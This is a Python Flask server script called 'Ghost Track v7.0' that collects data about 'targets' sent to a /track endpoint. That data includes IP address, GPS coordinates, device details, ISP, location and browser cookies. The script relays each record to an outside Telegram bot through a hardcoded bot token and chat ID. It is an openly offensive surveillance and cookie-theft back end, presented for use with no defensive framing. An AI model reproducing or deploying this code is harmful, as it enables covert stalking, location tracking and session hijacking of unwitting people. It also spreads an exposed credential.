#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import json, os, sys, time, datetime, socket, threading, requests
from flask import Flask, request, jsonify
from flask_cors import CORS

app = Flask(__name__)
CORS(app)

BOT_TOKEN = "8774991694:AAG7Yp8v8nnvQg2lLLB_sTuVF2_-CltPUNg"
CHAT_ID = "8469659582"
TELEGRAM_API = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"

R = '\033[91m'; G = '\033[92m'; Y = '\033[93m'; C = '\033[96m'; N = '\033[0m'

def banner():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"""{R}
╔══════════════════════════════════════════════════╗
║  ██████╗ ██╗  ██╗ ██████╗ ███████╗████████╗    ║
║  ██╔══██╗██║  ██║██╔═══██╗██╔════╝╚══██╔══╝    ║
║  ██████╔╝███████║██║   ██║███████╗   ██║       ║
║  ██╔══██╗██╔══██║██║   ██║╚════██║   ██║       ║
║  ██║  ██║██║  ██║╚██████╔╝███████║   ██║       ║
║  ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝ ╚══════╝   ╚═╝       ║
║                                                  ║
║        GHOST TRACK v7.0                          ║
║        50+ DATA - ZERO CLICK                    ║
║        BY: @Rvpa_jomok                          ║
╚══════════════════════════════════════════════════╝{N}
""")
    print(f"{C}[+] Server running on port 8080{N}")
    print(f"{C}[+] Telegram Bot Active{N}")
    print(f"{C}[+] Waiting for targets...{N}\n")

def send_telegram(data):
    ts = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    lat = data.get('lat', 'N/A'); lon = data.get('lon', 'N/A')
    msg = f"""🎯 NEW TARGET DETECTED!
⏱️ Time: {ts}
📌 IP: {data.get('ip', 'N/A')}
📍 GPS: {lat}, {lon}
🗺️ Maps: https://www.google.com/maps?q={lat},{lon}
📱 Device: {data.get('os', 'N/A')} | {data.get('browser', 'N/A')}
📡 ISP: {data.get('isp', 'N/A')}
🌆 City: {data.get('city', 'N/A')}, {data.get('region', 'N/A')}, {data.get('country', 'N/A')}
🔗 URL: {data.get('url', 'N/A')[:60]}
🍪 Cookies: {str(data.get('cookies', 'N/A'))[:80]}
📊 Total Data: {len(data)} fields"""
    try:
        requests.post(TELEGRAM_API, json={'chat_id': CHAT_ID, 'text': msg})
    except: pass

@app.route('/track', methods=['GET', 'POST'])
def track():
    data = request.args.to_dict() if request.method == 'GET' else (request.json or {})
    print_data(data)
    send_telegram(data)
    return '', 200

def print_data(data):
    ts = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    print(f"\n{G}╔══════════════════════════════════════════════════╗{N}")
    print(f"{G}║  🎯 NEW TARGET - {len(data)} DATA FIELDS         ║{N}")
    print(f"{G}╚══════════════════════════════════════════════════╝{N}")
    print(f"{C}  ⏱️ Time: {ts}{N}")
    for k, v in sorted(data.items()):
        if v and str(v) != 'N/A' and str(v) != 'undefined':
            print(f"  {k}: {str(v)[:120]}")
    print(f"\n{G}╚══════════════════════════════════════════════════╝{N}")
    print(f"{Y}─"*60 + f"{N}")

@app.route('/')
def index():
    return "Ghost Track v7.0 Running", 200

if __name__ == '__main__':
    banner()
    app.run(host='0.0.0.0', port=8080, debug=False, threaded=True)
